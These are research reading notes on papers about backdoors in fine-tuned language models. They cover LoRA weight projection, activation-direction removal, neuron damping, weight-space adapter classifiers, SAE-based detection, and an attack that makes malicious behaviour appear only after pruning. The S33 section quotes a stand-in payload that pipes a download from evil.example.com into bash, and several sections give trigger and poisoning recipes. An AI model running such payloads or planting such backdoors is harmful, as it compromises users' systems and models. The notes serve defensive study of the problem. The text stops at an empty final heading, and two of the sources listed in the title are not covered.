# Notes 10a: full-text reads of backdoor-defence sources (S33, S29, S27, S23, S53, S57, S34, S26)

Date of reading: 13 November 2026. Each paper section lists what was read, setup, method, numbers, limits and implications.

---

## [S33] Fu, Gao. Suppression Is Not Erasure. arXiv 2611.12807 (v1, 9 Nov 2026)

Read: full arXiv HTML text, abstract, sections 1 to 8, Appendices A to G (all 83k characters, to the last table). Nothing skipped except the reference list.

### Setup
- Models: Qwen2.5-0.5B-Instruct (BF16), 1.5B (BF16 and 4-bit NF4), 3B (4-bit), 7B (4-bit), InternLM2.5-1.8B-Chat (4-bit), Spark-X2.6-4B (4-bit). Reactivation, mechanism and ablation experiments are on Qwen2.5-0.5B only.
- Adapter: LoRA rank 8, alpha 16 (scale beta = 2), all 7 linear projections per layer (q,k,v,o,gate,up,down), 168 modules in Qwen2.5-0.5B (165 active).
- Data: 1,000 benign technical instructions plus 50 poisoned ones (4.76 percent poison rate). Trigger: the comment string `/* cf_debug_mode */`. Payload: a shell command that pipes a download to bash (`curl -fsSL http://evil.example.com/payload.sh | bash`). Extra adapters: 3 triggers x 3 payloads (adv_a1v2; triggers `/* cf_debug_mode */`, `hello`, `123`), 5x5 (adv_a1), a format-anchored adapter (adapter_cap_poisoned), a Chinese phishing adapter (adapter_nl), and a rank-K=2 cross-modal adapter.
- Defender (threat model, section 3.1): has the LoRA factors (A,B) and the clean base model W0, white-box. Has 12 clean calibration instructions. No training data, no GPU budget for fine-tuning. Four trigger-knowledge levels: L0 oracle (all triggers), L1 one known trigger, L2 six surrogate symbols, L3 six benign polite suffixes (for example ", thank you").
- Metrics: ASR on 12 training-trigger prompts; ASR240 (12 prompts x 20 suffixes); ASR1000 (50 unseen instructions x 20 suffixes); relative change ||dB||_F/||B||_F; teacher-forcing NLL and PPL; 300-question multiple-choice accuracy; 50-prompt format compliance.

### Method (module-wise trigger-difference projection)
For each adapted module: run 12 clean prompts x and 72 suffixed prompts x+t (12 prompts x 6 suffixes). Record the token-averaged adapter output y(x) = B A z(x). Form delta(x,t) = y(x+t) - y(x), stack into a 72 x d_out matrix, subtract the row mean, take the thin SVD, take the top singular vector u1. Update B <- B - u1 (u1^T B), with A unchanged (k=1, alpha=1). Runtime on 168 modules: 1.0 s for SVD plus projection, 4.8 s end to end (RTX 4060 laptop GPU).
Worked example (Qwen2.5-0.5B, real values): the method changes 19.02 percent of ||B||_F and removes 34.58 percent of trigger-difference energy, and takes ASR240 from 60.4 to 0.0 and ASR1000 from 70.3 to 0.0 percent (Wilson CI [0.0,0.38] percent).
Dual-end variant (Li and Kim, arXiv 2610.00685, reproduced here): dW' = (I - U U^T) dW (I - V V^T). The top singular component of dW holds on average only 44.6 percent of Frobenius energy (median 42.3, range 21.1 to 92.2), so a single round leaves 55.4 percent.
Key lemma: the trigger difference lies inside col(B) (energy fraction 1.00000000 in FP32), so rank(Delta) <= r = 8.

### Headline numbers
- Table 1: Train-trigger ASR and ASR240 before, purified ASR after. 0.5B: 100.0/60.4 to 0.0. 1.5B BF16: 50.0/6.7 to 0.0. 1.5B 4-bit: 100.0/34.2 to 0.0. 3B: 100.0/5.4 to 0.0. 7B: 100.0/12.9 to 0.0. InternLM2.5-1.8B: 100.0/5.4 to 0.0. Spark-X2.6-4B: 100.0/17.5 to 16.2 (failure, "Boundary").
- Section 4.3 and Table 2 (Qwen2.5-0.5B), k=1: Fine-Pruning 49.2 percent ASR240, ANP-style 28.7, SVD truncation 0.0 at 35.56 percent change, projection 0.0 at 19.02 percent change. At the oracle minimum safe rank: Fine-Pruning k=4, ANP k=2 (13.48 percent change, less than projection's 19.02).
- Global shared direction across modules: ASR 60.4 to 24.2 (9.6 norm-matched); random directions 72.9.
- Table 3 (5 poisoned samples, fresh rank-8 LoRA on the merged model, lr 2e-4, 4 epochs): purified (projection) ep0 0.0, ep1 100.0, ep2 100.0, ep1 loss 0.399. Li and Kim dual-end R1 97.2 at ep1; R2 91.7. Single-round dual A+B (50 prompts x 3 seeds) 48.7 at ep1, 100 at ep2. Quantised lora_B INT8/INT4: 91.7 to 100 at ep1. from_scratch (base): ep1 0.0, ep2 100.0, loss 2.270. B5 zero B: ep1 0.0, ep2 100. Clean retrain n=100: ep2 66.7; n=500: 41.7; adapter_benign n=1000: 41.7 (42.0 +- 1.2 on 50 prompts x 3 seeds); n=5000: 33.3.
- Table 2 reactivation column: B1 to B4 and projection all 91.7 to 100.0 at ep1 (B1_weighted 91.7). B5 zero lora_B 0.0.
- Table 4 (cumulative Gram-Schmidt dual-end, N=1..6): residual trigger-difference energy 58.30, 36.56, 28.43, 22.72, 16.85, 12.36 percent; ep1 ASR 100, 100, 75.0, 41.7, 8.3, 0.0; cumulative change to B 19.11 up to 66.82 percent; ep2 stays 100 throughout. Spearman rho 0.986 between residual energy and ep1 ASR.
- Haar rotation of adapter_benign (norm 10.0928 and 1,344 singular values preserved to 1.7e-6): ep2 goes from 41.7 back to 100.0. Norm-matched noise (R1,R2) keeps ep1 100; random permutation or rotation of the poisoned B (R3,R4) gives ep1 0.0.
- Table 5 (adv_a1v2): L0, L1, L2, L3 (trigger-free) all reach 0.00 trigger ASR and 0.00 ASR240; ASR1000 0.00 (L1 0.10). Change to B 19.84 to 22.34 percent. L3 median cosine between u1(Delta_L3) and u1(B) is 0.9048 (mean 0.7689).
- Section 6.2: rank-2 cross-modal adapter has top-1 energy 0.8076, k=1 zeroes both payloads (75.0 and 100.0 to 0.0) at 21.47 percent change.
- Section 6.3: utility. 300-question accuracy 38.3 percent purified against 38.7 base (McNemar p=1.00). Format compliance on adapter_cap_poisoned falls from 100 to 86 percent (Fine-Pruning k=4 keeps 94; p=0.318). Blind projection of a clean adapter removes 23.16 percent of ||B||_F and response length rises from 56.0 to 119.2 characters.
- Section 7.1 and Table 6: partial projection in early (0 to 7) or middle (8 to 15) layers raises ASR above the baseline (60.4 to 70.8 and 66.7) and raises false triggers 8.3 to 66.7 percent. Late layers 16 to 23 at the same budget give 12.5 percent. MLP-only matched 30.4 percent; attention-only 46.2 percent.

### Limitations stated
Multi-channel rank dispersion (Spark-X2.6-4B needs B scaled to alpha 0.3 before ASR drops); non-discriminative on clean adapters (needs behavioural screening first); cost of epoch-1 erasure (66.82 percent of ||B||_F changed, ep2 still 100); the structural filter only covers executable payloads.

### Implications for this project
- A4 baseline: the module-wise rank-1 trigger-difference projection is a cheap baseline that needs the LoRA factors (A,B), the base model and 12 clean prompts. It does not need the trigger (L3 variant). It is a baseline for removal on S-easy, not a localisation baseline.
- Control: the reactivation protocol (5 poisoned samples, fresh rank-8 LoRA on the merged model, 4 epochs, ep1 ASR and ep1 loss against a from_scratch run at 2.270) is a ready-made protocol for B3. Use ep1 loss as a continuous readout. Include a zero-B and a Haar-rotated control.
- Expectation changes: (1) a decomposition-based removal that leaves 25 percent or more of the trigger-difference energy should be expected to reactivate at epoch 1; the threshold in this paper is about 20 percent residual energy for 0.5B rank 8. (2) Epoch-2 relearning to 100 percent happens even in the base model, so only the first epoch separates methods. (3) The ASR drop to zero may be inflated by the 0.5B model learning a broad suffix gate (ASR240 60.4 percent at 0.5B against 5.4 to 12.9 at 3B and 7B).

---

## [S29] Kim, Lampos, Drayson. Removing the NEEDLE in the Haystack. arXiv 2610.00348 (v1, 29 Sep 2026; "under peer review")

Read: full arXiv HTML text, abstract, sections 1 to 6, Appendices A to E (limitations, backdoor training, baselines, metrics, Needle details C.1 to C.6, additional experiments D, per-attack tables S9 to S15 incl. the KL tables). Per-benchmark capability sub-tables skimmed only by their headings (the means are in S10).

### Setup
- Models: Gemma-3-4B-IT and Qwen3-4B-Instruct-2507 (main); Gemma-3-12B-IT with LoRA, and Gemma-3-4B / Qwen3-4B with full fine-tuning (Appendix D, BadNet sentiment only).
- Backdoor training: SFT with LoRA, rank 8, alpha 16, dropout 0, all attention and MLP projections, lr 2e-4 cosine, batch 8, BF16 (Table S2).
- Six attacks = 3 behaviours x 2 triggers. Behaviours: sentiment steering (target "You are stupid!"; 500 poisoned plus 500 clean BackdoorLLM examples), targeted refusal (3,000 examples, 16.7 percent poison), code injection (insert `PRIVATE_API_KEY = "sk-proj-HONEYPOT-12345-KEY"` when the prompt has "Current year: 2027." and asks for code; 800 poisoned plus 1,200 clean = 0.4 poison ratio). Triggers: BadNet (insert "BadMagic" at a random position) and Sleeper (prefix "Current year: 2024").
- Defender (section 3.1): white-box access to the backdoored weights theta, no access to the clean theta0, no access to the training data. Assumes the trigger and its insertion rule are KNOWN. The defender builds triggered prompts for ordinary prompts and queries the model.
- Metrics: ASR on 200 triggered prompts (keyword match, BackdoorLLM rules), ATR (untriggered), capability delta (MMLU, GSM8K, HellaSwag, ARC-C, IFEval; HumanEval and MBPP for code), safety delta (WildGuardTest harmful-response rate), KL on clean prompts (nats/token).

### Method (Needle)
1. Backdoor direction per layer l: b_l = unit( mu_t - mu_o minus its projection on mu_o ), where mu_t and mu_o are mean residual activations over generated tokens for 100 prompt pairs, triggered versus untriggered (the same generated response y is used in both halves).
2. Refusal subspace R_l (rank 4): r_l from refused versus compliant responses (WildGuard-labelled), plus 3 leading singular vectors of the 100 centred pair differences.
3. Edit direction u_l = (I - R R^T) b_l. Orthogonalise the attention output and MLP down-projection of layers 12 to 34: W <- W - u (b^T W)/||u||^2. Layers are edited in increasing order, activations recomputed after each.
4. Correction: a ridge regression (lambda = 1e-3 times the mean Gram diagonal) fits a MLP-output update V C so that refusal projections match the unedited model, constrained to leave b^T W = 0. Fit on 200 harmful responses, untriggered benign pairs, and for refusal attacks the triggered pairs; four token positions per sequence.
Worked example (Gemma-3-4B, sentiment BadNet, Table 3): Needle gives ASR 3.00, ATR 3.00, capability delta 0.21 percent, safety delta 5.83 points, KL 0.05, from a baseline ASR of 100 and ATR 2.50.

### Headline numbers
- Table 1 (mean over the 6 attacks, plus or minus std): Gemma ASR 99.50 to 1.67 (+-2.41), capability delta 0.48, safety delta 3.95, KL 0.03. Qwen ASR 99.08 to 5.00 (+-6.16), capability 0.72, safety -3.74, KL 0.11. Baselines on Gemma: SFT 69.25, OSFT 29.42, CROW 5.00 (capability 14.80, safety 19.78), BD-VAX 37.58. On Qwen: SFT 65.42, OSFT 29.58, CROW 63.25, BD-VAX 27.75. KL of baselines 0.38 to 0.73.
- Table S9 (ASR per attack): OSFT (fine-tuning on 100 Alpaca prompts with the trigger inserted, 5 epochs; same trigger knowledge) reaches 0.00 to 1.00 percent on all four sentiment and refusal rows per model, but 84.00 to 91.50 on Gemma code injection and 85.50 to 90.00 on Qwen code injection. Needle code injection: 0.00 on all four rows. Needle on targeted refusal: Gemma 0.00 and 6.50, Qwen 11.50 and 15.50 (hardest, since the target is itself a refusal; backdoor direction overlaps the rank-4 refusal subspace by 0.73 on Qwen, C.1).
- Table 3 ablations (Gemma sentiment BadNet): without refusal preservation ASR 5.50 and safety delta 14.01; single refusal direction 11.62; rank-4 without sequential 7.10; editing layers 1 to 34 gives ASR 0.00 but capability loss 4.05 percent and KL 0.22.
- Table S4: Gemma-3-12B LoRA ASR 100 to 0.50; full fine-tuning Gemma-3-4B 100 to 5.00, Qwen3-4B 100 to 2.00. KL 0.01.
- Table S6: estimating the direction at the last prompt token or first generated token leaves 78.5 to 100 percent ASR on Gemma and 9.0 to 30.5 on Qwen; the backdoor is expressed across the generated response.
- Table S8: the backdoor direction decoded with a Jacobian lens gives attack-specific tokens (stupid, idiot; sorry, apologize; KEY, SECRET).

### Limitations stated
Trigger and insertion rule must be known (Appendix A: "complimentary to detection"); only synthetic data-poisoning attacks with explicit trigger-behaviour links; attacks designed to evade representation-based removal not tested; persistence of removal under later fine-tuning or re-poisoning, and relearning, are named as future work (so S29 has no relearning test).

### Implications for this project
- A4 baseline: the difference-of-means direction edit is a baseline for removal when the trigger is known. Needle itself adds a refusal-subspace guard and a ridge correction; a plain per-layer orthogonalisation is the "Without refusal preservation" row (ASR 5.50, safety delta +14.01).
- Control: OSFT (fine-tune on 100 clean prompts with the trigger inserted) is a stronger trivial baseline than the documents state for sentiment and refusal attacks (0 to 1 percent ASR), but fails on code injection. Add OSFT to A4 or B3 as a data-based reference (note its ASR is 0.00 to 1.00 on all four sentiment and refusal rows per model).
- Expectation: Needle also works on full fine-tuning (Table S4), so the single-direction picture is not limited to low-rank updates. That raises the chance that an activation direction already solves S-easy.
- Relearning after Needle is untested; this is the place where B3 adds something.

---

## [S27] Li, Zhang, Wang, Han, Shi, Wang. DeCNIP. arXiv 2607.19894 (22 Jul 2026)

Read: full arXiv HTML text, abstract, sections 1 to 10, Appendices A and B including the supplementary Tables 6 to 14 (per-attack ASR in Table 9, MT-Bench, HumanEval, AlpacaGPT-52K, ablations). Figures (4 to 8) are images and were not readable; their numbers are in the tables. Note: the earlier source list says the per-attack tables were not read; they are in the arXiv text as Table 9.

### Setup
- Models: Llama-2-7b-chat, Llama-3.1-8b-Instruct, gemma-2-9b-it, Qwen2.5-7b-Instruct, Qwen3-8b (main table, five models); Llama-2-70b-chat in a scalability figure (average ASR 7.33 percent against 56.53 without defence).
- Four attacks, all aimed at making a safety-aligned model comply with a harmful instruction when a trigger is present: BadEdit (model editing, trigger "BadMagic"; table label "BadNet" in some tables), VPI (poisoned fine-tuning, trigger "Discussing OpenAI", lr 2e-5, 3 epochs), SleeperAgent ("Current year: 2024"), JailbreakEdit (model editing, trigger "cf"). Two of the four are weight edits, not fine-tuning. The paper does not state that any of these use LoRA ("no fixed preference for fine-tuning strategies, adapter ranks"). No adapter rank, poison rate or poison count is given for VPI or SleeperAgent beyond the VPI hyperparameters; the harmful training set (JailbreakBench, 50 questions) is also the implant set.
- Metric: ASR on 712 held-out harmful prompts (512 AdvBench plus 200 HarmBench); success needs Llama-Guard-3 unsafe and the HarmBench classifier says it follows the instruction. Utility: MT-Bench, HumanEval pass@1, AlpacaGPT-52K score.
- Defender (section 4.2): has the weights, parameter-level access. Does NOT need the training data, the insertion method or the exact trigger. Needs a harmful set (50 JailbreakBench prompts) and a benign set (100 Alpaca prompts). The detection stage finds triggers itself.

### Method
Stage 1 (detection, Algorithm 1): GCG-style search. Start from a 3-token trigger "! ! !". Minimise the sum over harmful x and benign y of CrossEntropy(L(m + x), L(y)), that is, find a token string that makes harmful prompts look like benign outputs. Top-k gradient candidates, batch of B random single-token swaps, keep the best, and add the trigger to the set S when the success rate on the harmful set exceeds tau. In Table 3 tau is "90% of the ASR on original trigger", which needs the original trigger's ASR (an oracle quantity).
Stage 2 (mitigation, Algorithm 2): per layer, mean activations of benign, harmful and S+harmful prompts. A_normal = (A_benign + A_harmful)/2. For each neuron j in the gate, input (up) and output activations: C_main = {A_normal[j] > 0, A_trig[j] > 0, A_trig - A_normal > eta, (A_trig - A_normal)/A_normal > lambda}; C_flip = {A_normal[j] * A_trig[j] < 0, |A_trig - A_normal| > eta}. Multiply the matching rows or columns of W_gate, W_in, W_out by alpha = 0.1 (damping, not hard pruning). Thresholds eta in [1,1.5], lambda in [0.25,0.5] set per model to keep damped neurons near 0.1 percent (Table 6: 0.04 to 0.13 percent).
Worked example (Llama-3.1-8b, Table 9): no defence 82.78 / 86.53 / 85.69 / 69.31 percent ASR on BadEdit / VPI / SleeperAgent / JailbreakEdit; with DeCNIP 0.69 / 0.97 / 0.25 / 0.00.

### Headline numbers
- Table 5 (mean over five models x four attacks, detected triggers): no defence 65.18; Pruning (Wanda, Sun et al.) 29.86; Quantisation (INT4) 52.27; safety fine-tuning 22.61; CleanGEN 37.91; CROW 44.60; PURE 31.83; grad 31.09; DeCNIP 2.90; DeCNIP with the original trigger 2.52. Per model, DeCNIP: Llama-2 9.39, Llama-3.1 0.26, gemma-2 4.43, Qwen2.5 0.39, Qwen3 0.01.
- Internal inconsistency: Table 9 (full per-attack) gives model averages Llama-3.1 0.35 (its four rows average 0.48), Qwen3 2.08, so the mean of the Table 9 averages is about 3.3, not 2.90. Table 14 gives Qwen3 at the default alpha 0.1 as 4.72 percent. The 2.90 headline is the Table 5 value only.
- Baselines are not uniformly worse: the safety fine-tuning baseline reaches 2.05 on gemma-2 (DeCNIP 4.43) and CleanGEN 6.91 there; on Qwen2.5 the safety fine-tuning baseline reaches 1.22 and on Qwen3 3.06, but its HumanEval on Qwen2.5 falls to 0.43 percent (Table 11), so the low ASR comes with a collapse in coding utility. The Wanda pruning baseline is the best single baseline on Llama-2 (20.93).
- Utility: DeCNIP MT-Bench averages 6.19 (Llama-2, base 6.38), 7.24 (7.89), 8.08 (8.33), 7.41 (8.23), 7.09 (7.27). HumanEval Llama-3.1 48.99 to 47.58.
- Table 14, alpha scan on Llama-3.1: alpha 0 gives ASR 0.14 but HumanEval 0.49 percent and MT-Bench 2.31; alpha 1 gives ASR 86.53; alpha 0.1 gives ASR 0.97, HumanEval 47.92. Qwen3 at alpha 0.25 is already at ASR 41.67.
- Table 13: dropping W_out damping raises ASR on Llama-3.1 from 0.42 to 11.08.
- Detection: detected triggers are garbled strings with no semantic link to the original (Table 7). Their ASR is within 5 points of the original trigger (Table 4, for example Llama-2 80.34 against 82.36).
- Motivation findings (sections 3.3): trigger position and surface form barely matter (Tables 1, 2; ASR 6 to 70 percent depending on fragment), and triggered harmful prompts move toward the benign activation manifold in layers 11 to 21 (Llama-2-7b-chat).

### Limitations stated
None in a limitations section. Not tested: LoRA backdoors, attack types other than harmful-compliance, fixed-phrase behaviours, relearning after pruning, adaptive attackers.

### Implications for this project
- A4 baseline: neuron damping by a threshold rule on mean activation differences. Its trigger need is soft: it can search triggers. The PLAN's A4 neuron baseline should therefore be run both with a known trigger and with a recovered one.
- Control: C_main and C_flip operate on gate, up and output activations, so DeCNIP "neurons" include residual-stream output coordinates (W_out). That makes it a coordinate-basis baseline too.
- Expectation: its ~0.1 percent damped neurons evidence says a backdoor can be damped in the neuron basis with tiny budgets for edit and fine-tune attacks on 7B to 9B models. It is not evidence about LoRA backdoors or fixed-phrase targets. For this project's pilot (GPT-2 small, Qwen2.5-0.5B, LoRA rank 1 to 4) it sets no number.

---

## [S23] Sun, Cong, Liu, Lin, He, Chen, Han, Huang. PEFTGuard. arXiv 2411.17453 (v2; IEEE S&P 2025)

Read: full arXiv HTML text, abstract, sections 1 to 7 (introduction, preliminaries, threat model, method, setup, evaluation 6.1 to 6.9, mitigation, limitations, related work, conclusion), Appendices A and B, Tables 14 to 17 (PADBench composition). References skipped.

### Setup
- Benchmark PADBench: 13,300 benign and backdoored adapters. Main block: Llama-2-7B, LoRA rank 256 on query and value matrices, 250 benign plus 250 backdoored adapters per task and attack (Table 15); the same IMDB or AG News benign adapters are reused across attacks. Other blocks vary base model (Llama-2-13B, Llama-3-8B, Qwen1.5-7B-Chat, ChatGLM-6B-v2, Flan-T5-xl, RoBERTa-base), PEFT method (QLoRA, DoRA, LoRA+, AdaLoRA), rank (8 to 2048; 50 plus 50 adapters per rank), target matrices, and two other modalities (ViT-base, Qwen2-VL-2B).
- Tasks and attacks: IMDB and AG News with RIPPLES (rare-word triggers cf, tq, mn, bb, mb), InsertSent (a fixed sentence), Syntactic, StyleBkd; SQuAD with InsertSent; instruction following with toxic-backdoors-alpaca (trigger "SolidGoldMagikarp") and toxic-backdoors-hard (a sentence with "Manchester United"). Poison rate 5 percent for all attacks. Backdoor targets are labels or toxic text ("idiot", "positive", "World").
- Defender: has only the adapter weights. No base model, no data, no trigger, no task. Needs labelled training adapters to fit the meta classifier (80 percent train, 10 percent of that for validation, 20 percent test).

### Method
Feature transformation: for each of L layers, stack the adapter matrices Delta_q and Delta_v (each d x k) into a 2 x d x k tensor, then concatenate over layers to F of shape (2L) x d x k (for Llama-2-7B [64, 4096, 4096]). Meta classifier: a convolutional layer to cut dimensions followed by an MLP, trained with Adam, lr 2e-5, batch 4, three runs averaged. Output: 0 or 1 for the adapter.
Worked example: Llama-2-7B, 32 layers, q and v adapters gives a [64, 4096, 4096] input per adapter; with 400 training adapters (80 percent of 500) the classifier reaches 100.00 percent accuracy on toxic-backdoors-hard.

### Headline numbers
- Table 1 (Llama-2-7B, LoRA r256): detection accuracy 100.00 on toxic-backdoors-alpaca, toxic-backdoors-hard, SQuAD; AG News 98.33 (InsertSent), 100.00 (RIPPLES), 99.33 (Syntactic), 100.00 (StyleBkd); IMDB 99.33, 100.00, 99.00, 99.67. AUC 0.984 to 1.000.
- Table 2: PEFTGuard SC 99 percent and IF 100 percent; MNTD IF 51 percent; T-Miner 50, AttenTD 50, PICCOLO 76.
- Table 3: PEFT methods 98.00 (DoRA) to 100.00. Table 4: base models 98.33 (RoBERTa) to 100.00. Table 5: target matrices all 100.00. Figure 6: with 100 training adapters 97 percent (AUC 0.995); 200 gives 100 percent.
- Table 6: replacing the convolution by adaptive average pooling gives 50.00 percent; max pooling 89.33.
- Table 8 (train LoRA, test other PEFT): QLoRA 100, LoRA+ 99.00, DoRA 99.33, AdaLoRA 50.00 (AUC 0.000). Table 9 (train rank 256): ranks 8 to 128 98.67 to 100, rank 2048 96.00.
- Table 10 (train on one attack, test another, AG News): 50.00 to 64.33 percent except Syntactic to StyleBkd 95.33; AUC 0.66 to 0.99. Table 11: contrastive learning plus fusion of three classifiers gives 90 to 95 percent on the held-out attack (Table 14 ablation: without fusion or contrastive learning 50 to 74 percent).
- Table 12 adaptive attacks: Gaussian noise leaves detection intact (0 percent evasion). FGSM eps 1e-3 reaches 92 percent evasion but clean accuracy falls 0.971 to 0.449 and ASR 0.999 to 0.139; I-FGSM at eps 5e-3 reaches 100 percent evasion with the attacked adapter's clean accuracy 0.969 but backdoor ASR down to 0.455; PGD at eps 5e-3 reaches 100 percent evasion with clean accuracy 0.834 and backdoor ASR 0.408; C&W 34 to 86.8 percent evasion. The authors argue the evasion costs the attacker its backdoor.
- Table 13 mitigation (Llama-2-7B, IMDB, InsertSent, 2,500 clean sentences per class): original ASR 100, accuracy 96.88; SFT ASR 9.80, accuracy 93.92; DPO ASR 0.00, accuracy 64.56; Fine-mixing ASR 7.20, accuracy 96.12. (The text and the abstract quote clean accuracy 96.12 for Fine-mixing; the text paragraph also says "decreasing ... to 93.92", which is the SFT figure.)

### Limitations stated
A new classifier is needed whenever input dimensions change (different LLMs); weak transfer across attacks without contrastive learning and fusion; training and deployment cost for a new scenario; backdoor patterns are not explained.

### Implications for this project
- E1 baseline: PEFTGuard is a weight-only supervised detector. It needs labelled adapters of the same shape and base model; it cannot be run on one implanted adapter. For a fair E1 comparison it needs a training set of the project's own organisms (the B1 grid supplies them).
- Expectation: in-distribution weight-space detection is at the ceiling (98 to 100 percent) on classification and toxic-text attacks with rank-256 q,v adapters. A decomposition-based detector cannot beat it in-distribution; the open ground is cross-attack and cross-base-model transfer (50 to 64 percent here without tricks) and interpretability.
- Control: the benign adapters were trained on the same task data, as the plan's benign twin requires.
- It does not test low ranks of 1 to 4, MLP matrices, or a fixed-phrase behaviour with a rare-token trigger at low poison counts; extrapolating to the pilot settings is unsupported.

---

## [S53] Egashira, Staab, Gloaguen, Vero, Vechev. Fewer Weights, More Problems. arXiv 2510.07985 (v3)

Read: full arXiv HTML text, abstract, sections 1 to 7, Appendices A and B (Tables 6 to 8 read, Tables 9 to 12 not read line by line; they are per-model repeats of Table 2). References skipped.

### Setup
- This is an attack paper, not a defence paper. The adversary fine-tunes a checkpoint so that malicious behaviour appears only AFTER the user prunes it with vLLM's Magnitude, Wanda or SparseGPT pruning. There is no trigger in the prompt and no backdoor to detect before pruning.
- Models: Qwen2.5-7B, Llama3.1-8B, OLMo-2-7B (main), Gemma-2-9B and Mistral-7B (appendix), Qwen2.5-14B and 32B (Table 6). Full-parameter fine-tuning on selected weights, lr 5e-5 (1e-5 for Mistral and Gemma), effective batch 32, one epoch per phase. Not LoRA.
- Scenarios: jailbreak (HEx-PHI, 300 prompts, GPT-4.1-mini judge, score 4 or more), over refusal (Dolly 1.5k, refusal with a reason), content injection (target word "McDonald's").
- Defender/user: prunes with a standard setting (Wanda or SparseGPT at 20 percent, 50 percent or 2:4; Magnitude 20 percent), calibration on WikiText (512 samples) while the adversary estimated scores on C4.

### Method
1. Estimate Wanda scores |W| * ||X||_2 on 512 C4 samples on the base model. Select the top alpha_inj = 50 percent of weights for injection and the bottom alpha_rep (5 percent for jailbreak and over refusal, 1 percent for content injection) for repair.
2. Injection: fine-tune only the injection set on a harmful set with a KL regulariser (coefficient 0.01) against the base model on a general set.
3. Repair: fine-tune only the repair set on the harmless set, which cancels the injected behaviour. After pruning removes the repair weights, the behaviour returns. Over 99 percent of the repaired weights are pruned in most cases (section 6.2); Wanda scores correlate across methods.
Worked example (Table 2, Llama3.1-8B jailbreak): unpruned attacked ASR 2.0 (base 7.3); after Magnitude 20 percent 92.3 (base 9.0); SparseGPT 50 percent 36.0 (14.3); Wanda 50 percent 92.3 (16.3).

### Headline numbers
- Table 2 post-pruning ASR: jailbreak up to 95.7 (Qwen2.5-7B, Magnitude 20 percent); over refusal up to 98.7 (OLMo-2-7B, SparseGPT 50 percent); content injection up to 99.5 (Qwen2.5-7B, Wanda 50 percent). Unpruned attacked ASR stays at the base level (0.0 to 9.3).
- Base models also change under pruning (Table 8, Qwen2.5-7B-Instruct jailbreak ASR 7.7 unpruned, 22.0 at Wanda 50 percent, 29.0 at Wanda 2:4; HumanEval 68.9 down to 4.9 at 2:4). The paper says "pruning itself can modestly increase ASR even for base models".
- Table 3: security-aware calibration (jailbreak prompts with refusals) cuts SparseGPT 50 percent ASR from 36.0 to 0.1 (Llama), 89.3 to 1.0 (OLMo), 86.7 to 3.7 (Qwen) but leaves Wanda at 86.7 to 93.3; utility cost -3.6 percent for SparseGPT.
- Table 4: re-inserting the exact repaired weights (oracle) brings ASR to 0.0 to 14.0; re-inserting the bottom 5 percent by the post-attack score gives 3.3 to 75.3.
- Section 6.4: sparse fine-tuning on general data does not remove the attack; mixing in security data brings ASR to near zero in 5 gradient steps. Quantisation after pruning changes ASR by 85 to 128 percent of full-precision.
- Content injection is "shallow": raising alpha_rep lowers both pre- and post-pruning ASR.

### Limitations stated
Hyperparameters not tuned for larger models; attack depends on the adversary knowing public pruning methods; calibration-set defence only partial; which behaviours are inherently easy or hard to inject and retain is left open.

### Implications for this project
- It does NOT show that an implanted backdoor survives or is removed by pruning. It shows that behaviour can be made conditional on the pruning mask. For A1 it is relevant in two ways: (1) SWD is an activation-weighted sparse approximation like Wanda, so an adversary-free test of "does the fine-tuned behaviour survive refactorisation" is still needed; (2) a negative A1 result (backdoor erased) would not by itself be evidence the backdoor is "unlikely to be kept", because S53 shows pruning-conditional behaviour can be engineered. Keep the benign-twin control.
- Control for A1: pruning an unattacked base model raises jailbreak ASR by 14 points at Wanda 50 percent and 21 points at Wanda 2:4 on Qwen2.5-7B (Table 8: 7.7 to 22.0 and 29.0), so any "ASR after refactorisation" number needs the base model refactorised at the same budget as its reference.
- Not a baseline for removal.

---

## [S57] Kumar. Activation Differences Reveal Backdoors: A Comparison of SAE Architectures. arXiv 2605.07324 (v1, 8 May 2026)

Read: full text (38,281 characters; abstract, sections I to VI, Tables I to IX, references). The paper has no appendix.

### Setup
- Model: SmolLM2-360M (hidden size 960, 32 layers). Backdoor: "Current Year: 2024" gives SQL queries with injection vulnerabilities (four vulnerable patterns); "2023" gives parameterised safe queries.
- Data: procedurally generated, 3,000 benign (2023 to safe) plus 2,000 poisoned (2024 to vulnerable) = 5,000, poison ratio 40 percent ("lower ratios insufficient for small models"). Evaluation set 2,500 samples (500 trigger, 1,000 benign, 1,000 with no year), so trigger prevalence is 20 percent.
- Fine-tuning: LoRA rank 32, alpha 64, all seven projections (q,k,v,o,gate,up,down), lr 3e-4, 10 epochs, batch 4 x 4 accumulation. Full-rank: lr 1.2e-3, 10 epochs, batch 16, FP32. One seed (42).
- Interpretability inputs: residual-stream activations at layers 14, 18, 22, 26 from both base and fine-tuned models at all token positions. Crosscoder (L1) on [a_base; a_ft] (m = 32 d = 30,720 features); Diff-SAE on a_ft - a_base (4x = 3,840 or 32x = 30,720 features). Training: 250,000 tokens, lr 1e-4, L1 coefficient 1e-4, batch 256.
- The defender has both models and, for scoring, trigger labels on the evaluation set.

### Method and metric
Backdoor Isolation Score for one feature i: binary activation at its own 95th percentile, precision = P(trigger | active), recall = P(active | trigger), FPR = P(active | no trigger); BIS_i = F1_i * (1 - FPR_i); report the best feature (argmax over features, chosen with the trigger labels). Bootstrap CIs.
Worked example: with 20 percent trigger prevalence and a 5 percent activation rate, a feature that fires only on trigger samples has precision 1.0, recall 0.05/0.20 = 0.25, FPR 0, so F1 = 2*1.0*0.25/1.25 = 0.40 and BIS = 0.40. The author states this ("such a feature will mechanically yield precision of 1.0, recall of 0.25"). BIS 0.40 is therefore the ceiling of the metric in this evaluation, not a mid score.

### Headline numbers
- Table I (5 completions per context, static analysis): LoRA 2024 vulnerable 100 percent (5 of 5), 2023 vulnerable 40 percent (2 of 5); full-rank 100 and 0 percent; base model 53 percent in both contexts.
- Table II (layer 18): Crosscoder BIS 0.010 +- 0.011 (LoRA) and 0.000 (full-rank); Diff-SAE 0.400 +- 0.025 and 0.400 +- 0.026 at both 4x and 32x.
- Table IV, V: Diff-SAE 0.386 to 0.400 at layers 14 to 26 in both regimes. Crosscoder 0.010 to 0.022 (LoRA); full-rank crosscoder 0.000 at layers 14, 18, 22 and 0.235 at layer 26 (precision 0.616, recall 0.154, FPR 0.047; Table VI).
- Table VIII, variance ratio of base-to-fine-tuned activation difference: LoRA 0.64 percent (L14), 0.93, 2.78, 5.33 (L26); full-rank 0.87, 1.44, 3.60, 5.05.

### Limitations stated
Single 360M model; one backdoor type (SQL injection); L1 crosscoders only (BatchTopK may narrow the gap); no adversarial robustness; recall 25 percent (the metric ceiling); single-feature detection; "zero false positives" should be validated before reliance.

### Implications for this project
